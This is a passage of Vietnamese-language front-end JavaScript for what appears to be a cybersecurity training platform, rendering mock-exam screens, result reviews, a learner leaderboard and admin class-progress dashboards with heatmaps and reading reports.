    return `<div class="row" style="gap:12px">${(() => { const q = X.course || exCourse(), R = q ? (window.ROADMAPS || {})[q] : RM; return R && R.modules[x.m] ? `<a href="#/lo-trinh/${x.m}" class="small" style="min-width:0;flex:1"><b>M${x.m}</b> ${esc(exModName(x.m))}</a>` : `<span class="small" style="min-width:0;flex:1"><b>M${x.m}</b> ${esc(exModName(x.m))}</span>`; })()}<span style="width:38%">${bar(p, tone(p))}</span><span class="num small" style="width:88px;text-align:right">${x.right}/${x.n} · ${p}%</span></div>`; }).join('')}</div>` : `<div class="empty">${empty}</div>`}</section>`;
}
function vExamRun() {
  const i = X.i, it = X.items[i], prac = X.mode === 'practice', chk = X.checked[i], pick = X.picks[i];
  const answered = X.picks.filter(p => p !== null).length, left = X.items.length - answered;
  return `<div class="page"><div class="focusbar"><div><div class="crumb">${ic('exam')} ${prac ? 'Luyện tập' : 'Bài thi'} · chế độ tập trung</div><h1>Câu ${i + 1} <span class="muted" style="font-weight:500">/ ${X.items.length}</span></h1></div>
    <div class="row"><span class="keys"><span><kbd>A</kbd>–<kbd>D</kbd> chọn</span><span><kbd>←</kbd> <kbd>→</kbd> chuyển câu</span>${prac ? '<span><kbd>Enter</kbd> câu tiếp</span>' : '<span><kbd>F</kbd> đánh dấu</span>'}</span><button class="btn ghost sm" data-act="xleave">${prac ? 'Tạm rời' : 'Tạm rời (đồng hồ vẫn chạy)'}</button></div></div>
   <div class="exam"><section class="card stack">
     <div class="row"><span class="pill acc">M${it.m}. ${esc(exModName(it.m))}</span>${X.flags[i] ? '<span class="pill warn">Đánh dấu xem lại</span>' : ''}</div>
     <p class="q-text">${esc(it.q)}</p>
     <div class="opts">${it.o.map((o, k) => { let c = ''; if (chk) { if (k === chk.correct) c = 'right'; else if (k === pick) c = 'wrong'; } else if (pick === k) c = 'sel';
       return `<button class="opt ${c}" data-act="pick" data-k="${k}" ${chk ? 'disabled' : ''}><b>${L4[k]}</b><span>${esc(o)}</span></button>`; }).join('')}</div>
     ${chk ? `<p class="note ${pick === chk.correct ? 'ok' : 'warn'}"><strong>${pick === chk.correct ? 'Chính xác.' : 'Chưa đúng.'}</strong> ${esc(chk.e)}</p>${i < X.items.length - 1 ? `<div><button class="btn" data-act="xgo" data-d="1">Câu tiếp ${ic('arrow')}</button></div>` : ''}` : ''}
     <div class="row between"><div class="row"><button class="btn ghost" data-act="xgo" data-d="-1" ${i === 0 ? 'disabled' : ''}>← Trước</button><button class="btn ghost" data-act="xgo" data-d="1" ${i === X.items.length - 1 ? 'disabled' : ''}>Sau →</button></div>
      ${prac ? '' : `<button class="btn ghost sm" data-act="xflag">${X.flags[i] ? 'Bỏ đánh dấu' : 'Đánh dấu xem lại'}</button>`}</div>
   </section>
   <aside class="card stack">
     ${prac ? '<div class="row between"><span class="small muted">Luyện tập</span><span class="pill">Không giới hạn giờ</span></div>' : `<div class="row between"><span class="small muted">Thời gian còn lại</span><span class="timer" data-deadline="${X.deadline}"></span></div>`}
     <div class="stack tight"><div class="row between small"><span>Đã trả lời</span><span class="num">${answered}/${X.items.length}</span></div>${bar(pct(answered, X.items.length), '')}</div>
     <div class="qnav">${X.items.map((x, n) => { let c = n === i ? 'cur ' : ''; const p = X.picks[n], ck = X.checked[n]; if (p !== null) c += prac && ck ? (p === ck.correct ? 'r ' : 'w ') : 'done '; if (X.flags[n]) c += 'flag';
       return `<button class="${c}" data-act="xjump" data-n="${n}" aria-label="Câu ${n + 1}">${n + 1}</button>`; }).join('')}</div>
     <button class="btn" data-act="xsubmit" ${X.busy ? 'disabled' : ''}>${armed && left ? `Còn ${left} câu trống. Bấm lần nữa để nộp` : prac ? 'Kết thúc luyện tập' : 'Nộp bài'}</button>
   </aside></div></div>`;
}
function reviewHtml(review, filter) {
  return review.map((x, n) => ({ x, n })).filter(o => filter !== 'wrong' || o.x.pick !== o.x.correct).map(({ x, n }) => `<section class="card stack">
    <div class="row"><span class="xs muted num" style="font-weight:600">Câu ${n + 1}</span><span class="pill">M${x.m}</span>${x.pick === x.correct ? '<span class="pill ok">Đúng</span>' : x.pick == null ? '<span class="pill bad">Bỏ trống</span>' : '<span class="pill bad">Sai</span>'}</div>
    <p class="q-text">${esc(x.q)}</p>
    <div class="opts">${x.o.map((o, k) => `<div class="opt ${k === x.correct ? 'right' : k === x.pick ? 'wrong' : ''}"><b>${L4[k]}</b><span>${esc(o)}</span></div>`).join('')}</div>
    <p class="note">${esc(x.e)}</p></section>`).join('') || '<div class="card empty">Không có câu sai nào.</div>';
}
function byModule(review) { const by = {}; review.forEach(x => { by[x.m] = by[x.m] || [0, 0]; by[x.m][1]++; if (x.pick === x.correct) by[x.m][0]++; }); return Object.keys(by).sort((a, b) => a - b).map(m => ({ m: Number(m), name: exModName(Number(m)), right: by[m][0], n: by[m][1] })); }
function vExamResult() {
  const r = X.result, a = r.attempt, qz = !!X.course, line = qz ? ((D[qzKey(X.course)] || {}).exam || { pass: 70 }).pass : 70, pass = a.pct >= line;
  return `<div class="page"><div class="page-head"><div><div class="crumb"><a href="#/thi-thu" data-act="xnew">Thi thử</a> / Kết quả</div><h1>Kết quả ${a.mode === 'exam' ? 'bài thi' : 'luyện tập'}</h1></div>
    <div class="row"><button class="btn" data-act="xnew">${ic('refresh')}Làm đề mới</button></div></div>
   <div class="tiles">
    <div class="tile"><span class="k">Tỷ lệ đúng</span><span class="v" style="color:var(--${pass ? 'ok' : 'bad'})">${a.pct}%</span><span class="d"><span class="pill ${pass ? 'ok' : 'bad'}">${pass ? 'Đạt' : 'Chưa đạt'} ngưỡng ${line}%</span></span></div>
    <div class="tile"><span class="k">Số câu đúng</span><span class="v">${a.correct}<small>/${a.n}</small></span><span class="d">${a.endedAt - a.startedAt < 60000 ? 'Dưới 1 phút' : Math.round((a.endedAt - a.startedAt) / 60000) + ' phút'} làm bài</span></div>
    ${a.mode === 'exam' && !qz ? `<div class="tile"><span class="k">Điểm xếp hạng</span><span class="v">${a.score}<small>/1000</small></span><span class="d">${r.record ? 'Kỷ lục mới của bạn' : 'Tốt nhất: ' + r.best}</span></div>` : ''}
   </div>
   ${qz ? qzModCard('Kết quả theo module', byModule(r.review), '') : accCard('Kết quả theo phần', a.mod ? '' : 'Đề cả 20 module được rút theo tỷ trọng domain của đề thật.', byModule(r.review))}
   <div class="row between"><h2>Xem lại từng câu</h2><div class="seg" role="group" aria-label="Lọc câu">${[['all', 'Tất cả'], ['wrong', 'Câu sai']].map(f => `<button data-act="xfilter" data-v="${f[0]}" aria-pressed="${(X.filter || 'all') === f[0]}">${f[1]}</button>`).join('')}</div></div>
   ${reviewHtml(r.review, X.filter)}</div>`;
}
async function startExam() {
  const course = exCourse();
  try { const d = await exApi('start', { n: Number(XS.n), mode: XS.mode, mod: Number(XS.mod) });
    X = { phase: 'run', course, id: d.id, mode: d.mode, items: d.items, i: 0, picks: d.items.map(() => null), flags: d.items.map(() => false), checked: d.items.map(() => null), deadline: d.deadline - d.serverNow + Date.now() };
    armed = false; render(); window.scrollTo(0, 0);
  } catch (e) { toast(e.message); }
}
async function submitExam() {
  if (X.busy) return; X.busy = true; render();
  try { const r = await exApi('submit', { id: X.id, picks: X.picks }); const course = X.course; X = { phase: 'result', course, result: r, filter: 'all' }; armed = false;
    if (r.record) toast('Kỷ lục mới: ' + r.best + ' điểm thi thử'); if (course) delete D[qzKey(course)]; else refreshOv(); render(); window.scrollTo(0, 0);
  } catch (e) { X.busy = false; toast(e.message); render(); }
}

/* ---------- xếp hạng ---------- */
let sortKey = 'total';
function vBoard() {
  if (ME.role === 'admin') need('classes', loadClasses);
  const crs = curCourse(); if (!crs) return skeleton('Xếp hạng');
  const cls = ME.role === 'admin' ? (CLS && (D.classes || []).some(c => c.id === CLS && c.courseId === crs.id) ? CLS : '') : ((curClass() || {}).id || ''), clsName = ME.role === 'admin' ? ((D.classes || []).find(c => c.id === cls) || {}).name : (curClass() || {}).name;
  const bkey = crs.id + '|' + cls; if (D.board && D.board.key !== bkey) delete D.board;
  if (!need('board', () => api('board?course=' + encodeURIComponent(crs.id) + (cls ? '&class=' + encodeURIComponent(cls) : '')).then(r => Object.assign(r, { key: bkey })))) return skeleton('Xếp hạng');
  const def = crs.kind === 'defense', keys = def ? [['total', 'Tổng'], ['exam', 'Thi thử'], ['lab', 'Lab'], ['scn', 'Tình huống'], ['ctf', 'CTF'], ['video', 'Video']] : crs.kind === 'ctf' || CTFC.has(crs.id) ? [['total', 'Tổng'], ...(hasExtra(crs) ? [['lab', 'Lab']] : []), ['ctf', 'CTF'], ...(CTFC.has(crs.id) && crs.kind !== 'ctf' ? [['video', 'Video']] : [])] : [['total', 'Tổng']];
  if (!keys.some(k => k[0] === sortKey)) sortKey = 'total';
  const rows = (D.board ? D.board.rows : []).slice().sort((a, b) => (b[sortKey] || 0) - (a[sortKey] || 0) || b.total - a.total), cols = keys.slice(1);
  // Xếp hạng kiểu thi đấu: cùng điểm ở cột đang xếp thì cùng hạng (1, 1, 3...). Chưa có điểm thì không xếp hạng.
  const val = r => r[sortKey] || 0, rank = []; rows.forEach((r, i) => { rank[i] = !val(r) ? 0 : i && val(rows[i - 1]) === val(r) ? rank[i - 1] : i + 1; });
  const mi = rows.findIndex(r => r.me), me = mi >= 0 ? rows[mi] : null, sk = (keys.find(k => k[0] === sortKey) || keys[0])[1], same = me && val(me) ? rows.filter(r => !r.me && val(r) === val(me)).length : 0, scored = rows.filter(r => val(r)).length;
  const meCard = !me || ME.role === 'admin' ? '' : `<section class="card" style="margin-bottom:16px"><div class="row between" style="flex-wrap:wrap;gap:12px">
     <div class="row" style="gap:16px;align-items:center"><span class="avatar" style="width:44px;height:44px;font-size:1rem">${esc(initials(me.name))}</span><div>
      <div class="small muted">Hạng của bạn${sortKey !== 'total' ? ' theo ' + esc(sk) : ''}</div>
      ${val(me) ? `<div style="font-size:1.5rem;font-weight:700" class="num">${rank[mi]}<span class="muted" style="font-size:1rem;font-weight:500">/${rows.length}</span> <span style="font-size:1rem;font-weight:600">· ${val(me)} điểm</span></div>
      <div class="xs muted">${same ? `Đồng hạng với ${same} người. ` : ''}${rank[mi] === 1 ? 'Bạn đang dẫn đầu.' : (() => { const up = rows.slice(0, mi).reverse().find(r => val(r) > val(me)); return up ? `Còn ${val(up) - val(me)} điểm nữa để lên hạng ${rank[rows.indexOf(up)]}.` : ''; })()}</div>`
      : `<div style="font-size:1.1rem;font-weight:600">Chưa có điểm</div><div class="xs muted">${scored ? `${scored}/${rows.length} người đã có điểm. ` : ''}${hasExtra(crs) && !def ? 'Làm một nhiệm vụ lab hoặc giải một bài CTF để lên bảng.' : CTFC.has(crs.id) || crs.kind === 'ctf' ? 'Giải một bài CTF để lên bảng.' : 'Làm bài để lên bảng.'}</div>`}
     </div></div>
     <button class="btn ghost sm" data-act="tome">Xem dòng của tôi</button></div></section>`;
  return `<div class="page"><div class="page-head"><div><h1>Xếp hạng</h1><p class="sub">${clsName ? esc(clsName) + ' · ' : ''}${esc(crs.name)}. ${def ? 'Tổng XP gồm điểm thi thử tốt nhất, lab, tình huống, CTF và video đã xem.' : crs.kind === 'ctf' ? 'XP tính theo điểm CTF đã giải.' : hasExtra(crs) ? 'XP gồm lab, điểm CTF đã giải và bài giảng đã xem.' : CTFC.has(crs.id) ? 'XP gồm điểm CTF đã giải và bài giảng đã xem.' : 'XP tính theo số bài giảng đã xem.'}</p></div>${ME.role === 'admin' ? classPicker(crs.id) : ''}
    ${keys.length > 1 ? `<div class="seg" role="group" aria-label="Sắp xếp theo">${keys.map(k => `<button data-act="sort" data-k="${k[0]}" aria-pressed="${k[0] === sortKey}">${k[1]}</button>`).join('')}</div>` : ''}</div>
   ${meCard}<section class="card flush"><div class="tbl-wrap"><table><thead><tr><th>#</th><th>Học viên</th>${def ? '<th>Hạng</th>' : ''}<th class="r">Tổng XP</th>${cols.map(k => `<th class="r">${k[1]}</th>`).join('')}</tr></thead><tbody>
   ${rows.map((r, i) => { const t = tierOf(r.total); return `<tr class="${r.me ? 'me' : ''}" ${r.me ? 'id="board-me"' : ''}><td class="num">${rank[i] || '<span class="muted">–</span>'}</td><td><span class="name-cell"><span class="avatar">${esc(initials(r.name))}</span><strong>${esc(r.name)}${r.me ? ' <span class="pill acc">Bạn</span>' : ''}</strong></span></td>${def ? `<td><span class="row" style="gap:6px">${badge(t.i, 20)}<span class="small">${esc(t.name)}</span></span></td>` : ''}<td class="r num"><strong>${r.total}</strong></td>${cols.map(k => `<td class="r num">${r[k[0]] || 0}</td>`).join('')}</tr>`; }).join('') || `<tr><td colspan="${3 + cols.length + (def ? 1 : 0)}"><div class="empty">Chưa có học viên nào trong khóa.</div></td></tr>`}
   </tbody></table></div></section></div>`;
}

/* ---------- quản trị: tình hình lớp ---------- */
let CLS = '';
try { CLS = localStorage.getItem('ce-class') || ''; } catch (e) {}
// Bộ lọc quản trị theo khóa đang chọn; lớp đã chọn chỉ dùng nếu thuộc khóa đó.
const clsInCourse = () => { const c = curCourse(), k = (ME.classes || []).find(x => x.id === CLS); return k && c && k.courseId === c.id ? CLS : ''; };
const sumQ = () => 'course=' + encodeURIComponent((curCourse() || {}).id || '') + (clsInCourse() ? '&class=' + encodeURIComponent(clsInCourse()) : '');
const loadSum = () => api('admin/summary?' + sumQ());
const loadClasses = () => api('admin/classes').then(d => d.classes);
const csvHref = () => 'api/admin/export.csv?' + sumQ();
function classPicker(courseId) {
  const cs = (D.classes || []).filter(c => !courseId || c.courseId === courseId); if (CLS && !(D.classes || []).some(c => c.id === CLS)) CLS = '';
  if (cs.length < 2 && !clsInCourse()) return '';
  return `<label class="row" style="gap:8px;font-size:.86rem;font-weight:600;color:var(--ink-2)">Lớp<select data-chg="cls" style="width:auto;min-width:160px">${cs.length > 1 ? `<option value="">Tất cả các lớp</option>` : ''}${cs.map(c => `<option value="${c.id}" ${CLS === c.id ? 'selected' : ''}>${esc(c.name)}</option>`).join('')}</select></label>`;
}
let modSort = 'm';
function attention(rows) {
  const out = [], wk = 7 * 864e5;
  for (const r of rows) {
    if (r.disabled) continue;
    if (!r.lastLogin) out.push([r, 'Chưa đăng nhập lần nào', 'lock', 0]);
    else if (Date.now() - r.lastSeen > wk) out.push([r, 'Không hoạt động ' + ago(r.lastSeen).toLowerCase(), 'clock', 1]);
    else if (r.status === 'help') out.push([r, `Sẵn sàng ${r.ready}%, cần hỗ trợ`, 'alert', 2]);
    else if (r.status === 'study') out.push([r, `Sẵn sàng ${r.ready}%` + (r.weak.length ? `, yếu ${r.weak.map(m => 'M' + m).join(', ')}` : ''), 'target', 3]);
  }
  return out.sort((a, b) => b[3] - a[3] || (a[0].ready || 0) - (b[0].ready || 0));
}
// Tình hình lớp: 4 thẻ chỉ số, rồi chia tab để trang không quá dài. Số liệu thi thử theo đúng khóa đang chọn
// (mỗi khóa có ngân hàng câu hỏi riêng); khóa chỉ có CTF thì ẩn phần thi thử.
let CL_TAB = 'tong-quan';
function vClass() {
  need('classes', loadClasses);
  if (!need('sum', loadSum)) return skeleton('Tình hình lớp');
  const S = D.sum; if (!S) return skeleton('Tình hình lớp');
  const saved = DOMS; if (S.exam && S.exam.doms) DOMS = S.exam.doms;
  try { return vClassBody(S); } finally { DOMS = saved; }
}
function vClassBody(S) {
  const crs = curCourse(), rows = S.students.filter(r => !r.disabled), T = S.totals, ex = !!S.exam;
  const withReady = rows.filter(r => r.ready != null), avgReady = withReady.length ? Math.round(withReady.reduce((s, r) => s + r.ready, 0) / withReady.length) : null;
  const passN = withReady.filter(r => r.ready >= 70).length;
  const dist = ['ready', 'near', 'study', 'help', 'none'].map(k => [k, rows.filter(r => r.status === k).length]);
  const totalAns = S.modules.reduce((s, m) => s + m.n, 0), att = attention(rows);
  const tabs = [['tong-quan', 'Tổng quan'], ...(ex ? [['nhiet', 'Bản đồ nhiệt']] : []), ['tai-lieu', `Tài liệu${S.reads && S.reads.docs.length ? ' · ' + S.reads.docs.length : ''}`], ['hoat-dong', 'Hoạt động']];
  if (!tabs.some(t => t[0] === CL_TAB)) CL_TAB = 'tong-quan';
  const tile = (icn, k, v, d, color) => `<div class="tile"><span class="k">${ic(icn)}${k}</span><span class="v" ${color ? `style="color:var(--${color})"` : ''}>${v}</span><span class="d">${d}</span></div>`;
  const attList = att.length ? `<div class="list">${att.slice(0, 6).map(([r, why, icn]) => `<a href="#/hoc-vien/${r.id}"><span class="feed-ic">${ic(icn)}</span><div class="grow"><strong class="small">${esc(r.name)}</strong><p class="xs muted">${esc(why)}</p></div>${r.status !== 'none' ? statusPill(r.status) : ''}</a>`).join('')}</div>${att.length > 6 ? `<a class="xs" href="#/hoc-vien" style="display:inline-block;margin-top:10px">Xem cả ${att.length} học viên ở mục Học viên ${ic('arrow')}</a>` : ''}` : '<p class="small muted">Không có học viên nào cần chú ý.</p>';
  const overview = `${ex ? `<section class="card stack"><div class="card-h" style="margin:0"><div><h2>Mức sẵn sàng thi</h2><p class="xs muted">Trung bình 3 bài thi gần nhất từ 10 câu trở lên · Sẵn sàng ≥ 80% · Gần đạt 70–79% · Cần ôn 50–69% · Cần hỗ trợ &lt; 50%</p></div><span class="small muted">${rows.length} học viên</span></div>
      <div class="segbar" role="img" aria-label="${dist.map(d => STATUS[d[0]][0] + ' ' + d[1]).join(', ')}">${dist.filter(d => d[1]).map(d => { const w = d[1] / Math.max(1, rows.length) * 100; return `<span class="c-${d[0]}" style="flex:${d[1]} 1 0" tabindex="0" data-tip="${d[1]} học viên · ${Math.round(w)}%|${STATUS[d[0]][0]}">${w >= 8 ? d[1] + (w >= 16 ? ' · ' + Math.round(w) + '%' : '') : ''}</span>`; }).join('')}</div>
      <div class="legend">${dist.map(d => `<span><i class="c-${d[0]}"></i>${STATUS[d[0]][0]} <strong class="num" style="color:var(--ink)">${d[1]}</strong></span>`).join('')}</div></section>` : ''}
    <div class="cl-grid">
     ${ex ? accCard('Độ chính xác của cả lớp', `<span class="num">${totalAns}</span> lượt trả lời.${ACC_BY === 'mod' ? ` <a href="#" data-act="modsort" data-v="${modSort === 'acc' ? 'm' : 'acc'}">${modSort === 'acc' ? 'Xếp theo thứ tự module' : 'Xếp module yếu nhất lên trước'}</a>` : ''}`, S.modules, { sort: modSort, empty: 'Chưa có bài làm nào.' }) : ''}
     <div class="stack" style="gap:16px">
      <section class="card"><div class="card-h"><h2>Cần chú ý</h2><span class="pill ${att.length ? 'warn' : 'ok'} num">${att.length}</span></div>${attList}</section>
      ${ex ? `<section class="card"><div class="card-h"><div><h2>Câu cả lớp hay sai</h2><p class="xs muted">Câu có từ 3 lượt trả lời</p></div></div>
       ${S.hard.length ? `<div class="list">${S.hard.slice(0, 5).map(h => `<div><span class="pill ${tone(h.pct)} num" style="min-width:48px;justify-content:center">${h.pct}%</span><div class="grow"><p class="small">${esc(h.q)}</p><p class="xs muted">M${h.m} · đáp án: ${esc(h.a)} · ${h.right}/${h.n} đúng</p></div></div>`).join('')}</div>` : '<p class="small muted">Chưa đủ dữ liệu.</p>'}</section>` : ''}
     </div></div>`;
  const body = CL_TAB === 'nhiet' ? heatmap(rows) : CL_TAB === 'tai-lieu' ? (readReport(S.reads) || '<div class="card empty">Khóa này chưa có tài liệu.</div>') : CL_TAB === 'hoat-dong' ? `<section class="card">${feed(S.events, true)}</section>` : overview;
  return `<div class="page">
   <div class="page-head"><div><h1>Tình hình lớp</h1><p class="sub">Khóa <strong>${esc(crs ? crs.name : '')}</strong>${ex ? ` · thi thử ${esc(S.exam.code)} chấm trên máy chủ` : ''}.</p></div>
    <div class="row">${classPicker(crs && crs.id)}<button class="btn ghost" data-act="reload" aria-label="Làm mới">${ic('refresh')}Làm mới</button><a class="btn ghost" href="${csvHref()}" download>${ic('down')}Xuất CSV</a></div></div>
   ${!rows.length ? `<section class="card stack"><h2>Lớp chưa có học viên</h2><p class="muted">Đưa mã lớp ở mục Lớp học cho học viên để họ tự đăng ký, hoặc tạo tài khoản sẵn ở mục Tài khoản.</p><div class="row"><a class="btn" href="#/lop-hoc">${ic('cls')}Xem mã lớp</a><a class="btn ghost" href="#/tai-khoan">${ic('plus')}Tạo tài khoản</a></div></section>` : ''}
   <div class="grid g4">
    ${tile('users', 'Học viên', T.students, `${T.active7} hoạt động trong 7 ngày`)}
    ${tile('clock', 'Hoạt động hôm nay', T.active1, 'trong 24 giờ qua')}
    ${ex ? tile('exam', 'Bài đã làm', T.attempts, `${T.exams7} bài thi trong 7 ngày`) : tile('doc', 'Tài liệu', S.reads ? S.reads.docs.length : 0, 'được giao cho lớp')}
    ${ex ? tile('target', 'Sẵn sàng trung bình', avgReady != null ? avgReady + '%' : '—', `${passN}/${withReady.length} học viên đạt từ 70%`, avgReady == null ? '' : tone(avgReady)) : tile('alert', 'Cần chú ý', att.length, 'chưa đăng nhập hoặc lâu không học', att.length ? 'warn' : '')}
   </div>
   <div class="tabs" role="tablist">${tabs.map(t => `<button role="tab" data-act="cltab" data-v="${t[0]}" aria-selected="${CL_TAB === t[0]}">${t[1]}</button>`).join('')}</div>
   ${body}
  </div>`;
}
const HEAT_BINS = [[0, 'h1', '< 50%'], [50, 'h2', '50–69%'], [70, 'h3', '70–84%'], [85, 'h4', '≥ 85%']];
function heatmap(rows) {
  const list = rows.filter(r => r.answered).sort((a, b) => (a.bp ?? 101) - (b.bp ?? 101) || a.name.localeCompare(b.name, 'vi'));
  const none = rows.length - list.length;
  return `<section class="card flush"><div class="card-h"><div><h2>Bản đồ nhiệt: học viên × domain</h2><p class="small muted">Tỷ lệ đúng của từng người ở ${DOMS.length} domain đề thi. Ô càng đậm càng tốt, ô xám là chưa làm câu nào. Người yếu nhất xếp trên cùng.</p></div>
    <div class="scale">${HEAT_BINS.map(b => `<i style="background:var(--seq-${b[1].slice(1)})"></i><span>${b[2]}</span>`).join(' ')}</div></div>
   ${list.length ? `<div class="tbl-wrap" style="padding:10px 8px 8px"><table class="heat"><thead><tr><th>Học viên</th>${DOMS.map(d => `<th title="${esc(d.name)}">D${d.id}<small>${esc(d.vi)} · ${d.w}%</small></th>`).join('')}<th style="text-align:right">Ước tính</th></tr></thead><tbody>
    ${list.map(r => `<tr><td class="nm"><a href="#/hoc-vien/${r.id}">${esc(r.name)}</a></td>${DOMS.map((d, i) => { const [ok, n] = (r.doms || [])[i] || [0, 0], p = n ? pct(ok, n) : null, b = p == null ? null : HEAT_BINS.filter(x => p >= x[0]).pop();
      return `<td><span class="c ${b ? b[1] : 'h0'}" tabindex="0" data-tip="${p == null ? 'Chưa có dữ liệu' : p + '% · ' + ok + '/' + n + ' câu'}|${esc(r.name)} · D${d.id} ${esc(d.vi)}">${p == null ? '—' : p}</span></td>`; }).join('')}
      <td class="est" style="color:var(--${r.bp == null ? 'muted' : tone(r.bp)})">${r.bp != null ? r.bp + '%' : '—'}</td></tr>`).join('')}</tbody></table></div>` : '<div class="empty">Chưa có học viên nào làm bài.</div>'}
   ${none && list.length ? `<p class="xs muted" style="padding:0 18px 14px">${none} học viên chưa làm câu nào không hiện trong bảng.</p>` : ''}</section>`;
}
/* Báo cáo tiến độ đọc tài liệu: bảng theo tài liệu + ma trận học viên × tài liệu */
let RD_ALL = false;
function readReport(R) {
  if (!R || !R.docs.length) return '';
  const M = R.matrix, docs = R.docs, cellsOf = m => m.cells.filter(v => v != null);
  const never = M.filter(m => cellsOf(m).length && cellsOf(m).every(v => v < 0)), aud = docs.reduce((a, d) => a + d.audience, 0);
  const avg = aud ? Math.round(docs.reduce((a, d) => a + d.avg * d.audience, 0) / aud) : 0, doneAll = M.filter(m => cellsOf(m).length && cellsOf(m).every(v => v >= 90)).length;
  const bin = v => v == null ? 'na' : v < 0 ? 'h0' : v >= 90 ? 'h4' : v >= 50 ? 'h3' : v >= 20 ? 'h2' : 'h1';
  const rowsM = M.slice().sort((a, b) => { const s = m => { const c = cellsOf(m); return c.length ? c.reduce((x, v) => x + Math.max(0, v), 0) / c.length : 101; }; return s(a) - s(b) || a.name.localeCompare(b.name, 'vi'); });
  const shown = RD_ALL ? rowsM : rowsM.slice(0, 15);
  return `<section class="card flush rd-rep"><div class="card-h"><div><h2>Tiến độ đọc tài liệu</h2><p class="small muted">${docs.length} tài liệu · tính theo số trang/slide học viên đã xem. Xem hết = từ 90% số trang.</p></div>
      <div class="scale"><i class="h0"></i><span>Chưa mở</span> <i class="h1"></i><span>&lt; 20%</span> <i class="h2"></i><span>20–49%</span> <i class="h3"></i><span>50–89%</span> <i class="h4"></i><span>Xem hết</span></div></div>
    <div class="tiles rd-tiles"><div class="tile"><span class="k">${ic('doc')}Mức đọc trung bình</span><span class="v">${avg}%</span><span class="d">trên mọi tài liệu được giao</span></div>
      <div class="tile"><span class="k">${ic('check')}Xem hết mọi tài liệu</span><span class="v">${doneAll}<small>/${M.length}</small></span><span class="d">học viên</span></div>
      <div class="tile"><span class="k">${ic('clock')}Chưa mở tài liệu nào</span><span class="v" style="color:var(--${never.length ? 'warn' : 'ok'})">${never.length}</span><span class="d">${never.slice(0, 3).map(m => esc(m.name)).join(', ')}${never.length > 3 ? '…' : ''}</span></div></div>
    <div class="tbl-wrap"><table class="rd-docs"><thead><tr><th>#</th><th>Tài liệu</th><th>Lớp</th><th class="r">Đã mở</th><th class="r">Xem hết</th><th>Mức đọc TB</th><th>Lần đọc cuối</th><th></th></tr></thead><tbody>
      ${docs.map((d, i) => `<tr><td class="num muted">${i + 1}</td><td><strong class="small">${esc(d.title)}</strong><div class="xs muted">${d.kind === 'slide' ? 'Slide' : 'PDF'}${d.pages ? ' · ' + d.pages + ' trang' : ''} · ${esc(d.course)}</div></td><td class="small">${esc(d.cls || 'Cả khóa')}</td>
        <td class="r num">${d.opened}/${d.audience}</td><td class="r num">${d.done}</td><td style="min-width:140px"><div class="row" style="gap:8px;flex-wrap:nowrap">${bar(d.avg, 'ok')}<span class="num small">${d.avg}%</span></div></td>
        <td class="xs muted">${d.last ? ago(d.last) : '—'}</td><td class="r"><button class="btn ghost sm" data-act="docreads" data-id="${d.id}">Chi tiết</button></td></tr>`).join('')}</tbody></table></div>
    <div class="tbl-wrap" style="padding:6px 8px 8px"><table class="heat rd-mx"><thead><tr><th>Học viên</th>${docs.map((d, i) => `<th title="${esc(d.title)}">${i + 1}</th>`).join('')}<th>Xem hết</th></tr></thead><tbody>
      ${shown.map(m => { const c = cellsOf(m); return `<tr><td class="nm"><a href="#/hoc-vien/${m.id}">${esc(m.name)}</a></td>${m.cells.map((v, i) => `<td><span class="c ${bin(v)}" tabindex="0" data-tip="${v == null ? 'Không được giao' : v < 0 ? 'Chưa mở' : v >= 90 ? 'Xem hết (' + v + '%)' : 'Đã xem ' + v + '%'}|${esc(m.name)} · ${esc(docs[i].title)}">${v == null ? '' : v < 0 ? '·' : v >= 90 ? '✓' : v}</span></td>`).join('')}<td class="est num">${c.filter(v => v >= 90).length}/${c.length}</td></tr>`; }).join('')}</tbody></table></div>
    ${rowsM.length > 15 ? `<p style="padding:0 18px 14px"><button class="btn ghost sm" data-act="rdall">${RD_ALL ? 'Thu gọn' : `Xem cả ${rowsM.length} học viên`}</button> <span class="xs muted">Xếp từ người đọc ít nhất.</span></p>` : ''}</section>`;
}
const EV_IC = { Flashcard: 'cards', 'Lộ trình': 'map', 'Tự đăng ký': 'users', 'Đăng nhập': 'key', 'Nộp bài': 'exam', Lab: 'term', 'Tình huống': 'shield', CTF: 'flag', 'Prompt AI': 'msg', 'Bài tập': 'exam', 'Đọc tài liệu': 'doc', 'Tải tài liệu': 'doc', 'Thảo luận': 'msg', 'Tham gia lớp': 'users', 'Đấu trường (Cyber Range)': 'flag' };
function feed(ev, withName) {
  if (!ev.length) return '<p class="small muted">Chưa có hoạt động.</p>';
  return `<div class="list">${ev.map(e => `<div><span class="feed-ic">${ic(EV_IC[e.type] || 'check')}</span><div class="grow small">${withName ? `<a href="#/hoc-vien/${e.uid}" style="font-weight:600;text-decoration:none;color:var(--ink)">${esc(e.name)}</a> · ` : ''}${esc(e.type)}${e.detail ? ': ' + esc(e.detail) : ''}</div><span class="t">${ago(e.t)}</span></div>`).join('')}</div>`;
}

/* ---------- quản trị: học viên ---------- */
let HV = { q: '', st: 'all', sort: 'name', dir: 1 };
// Bảng học viên cho khóa không phải Proactive Defense (CTF, video): bài tập, điểm TB, tài liệu, CTF/video, hoạt động.
// Lớp của học viên trong khóa đang xem (ẩn lớp của khóa khác), dạng thẻ nhỏ.
function hvCls(r) {
  const crs = curCourse(), ks = (D.classes || []).filter(c => (r.classIds || []).includes(c.id) && (!crs || c.courseId === crs.id));
  return ks.length ? ks.map(c => `<span class="pill">${esc(c.name)}</span>`).join(' ') : `<span class="xs muted">${esc(r.className || '—')}</span>`;
}
function hvName(r) {
  const tags = [r.disabled ? '<span class="pill">Đã khóa</span>' : '', r.staff ? '<span class="pill info">Trợ giảng</span>' : '', !r.disabled && r.mustChange ? '<span class="pill warn" title="Chưa đổi mật khẩu tạm, tức là chưa đăng nhập lần nào">Chưa kích hoạt</span>' : ''].filter(Boolean).join('');
  return `<td><span class="name-cell"><span class="avatar">${esc(initials(r.name))}</span><span><strong>${esc(r.name)}</strong><span>${esc(r.username)}${tags ? ' ' + tags : ''}</span></span></span></td>`;
}
const hvSeen = r => `<td class="small nowrap ${r.lastSeen && Date.now() - r.lastSeen < 7 * 864e5 ? '' : 'muted'}">${ago(r.lastSeen)}</td>`;
function extTable(rows, showCls, th, S) {
  const E = r => r.ext || {}, ctf = S.kind === 'ctf' || S.students.some(r => E(r).ctfN), vid = S.students.some(r => E(r).vidsN), asg = S.students.some(r => E(r).asgN), lab = hasExtra(curCourse());
  const cols = 3 + (showCls ? 1 : 0) + (asg ? 2 : 0) + (lab ? 1 : 0) + (ctf ? 1 : 0) + (vid ? 1 : 0);
